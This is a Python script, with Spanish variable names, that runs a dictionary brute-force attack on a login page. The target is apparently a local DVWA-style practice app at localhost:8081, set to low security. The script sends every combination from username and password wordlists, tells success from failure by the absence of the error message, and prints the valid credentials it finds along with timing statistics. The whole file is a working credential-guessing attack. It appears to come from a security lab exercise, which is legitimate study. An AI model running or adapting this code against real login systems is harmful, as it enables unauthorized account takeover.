import requests
import time

def cargar_lista(archivo):
    with open(archivo, 'r') as f:
        return [linea.strip() for linea in f.readlines()]

def brute_force_attack():
    target_url = "http://localhost:8081/vulnerabilities/brute/"
    cookies = {
        'PHPSESSID': 'idculhmfuhfg0drdckhce9n530',
        'security': 'low'
    }
    
    usuarios = cargar_lista('users.txt')
    contraseñas = cargar_lista('passwords.txt')
    
    credenciales_validas = []
    intentos = 0
    start_time = time.time()
    
    for usuario in usuarios:
        for contraseña in contraseñas:
            intentos += 1
            params = {
                'username': usuario,
                'password': contraseña,
                'Login': 'Login'
            }
            
            try:
                response = requests.get(target_url, params=params, cookies=cookies)
                
                if "Username and/or password incorrect" not in response.text:
                    credenciales_validas.append((usuario, contraseña))
                    print(f"[✓] Login exitoso: {usuario} / {contraseña}")
                else:
                    print(f"[ ] Intento {intentos}: {usuario} / {contraseña} - Fallido")
                    
            except requests.RequestException as e:
                print(f"[!] Error: {e}")
    
    end_time = time.time()
    tiempo_total = end_time - start_time
    
    print(f"\n--- RESULTADOS ---")
    print(f"Tiempo total: {tiempo_total:.2f} segundos")
    print(f"Intentos realizados: {intentos}")
    print(f"Credenciales válidas encontradas: {len(credenciales_validas)}")
    
    for usuario, contraseña in credenciales_validas:
        print(f"  {usuario} / {contraseña}")
    
    return credenciales_validas, tiempo_total, intentos

if __name__ == "__main__":
    brute_force_attack()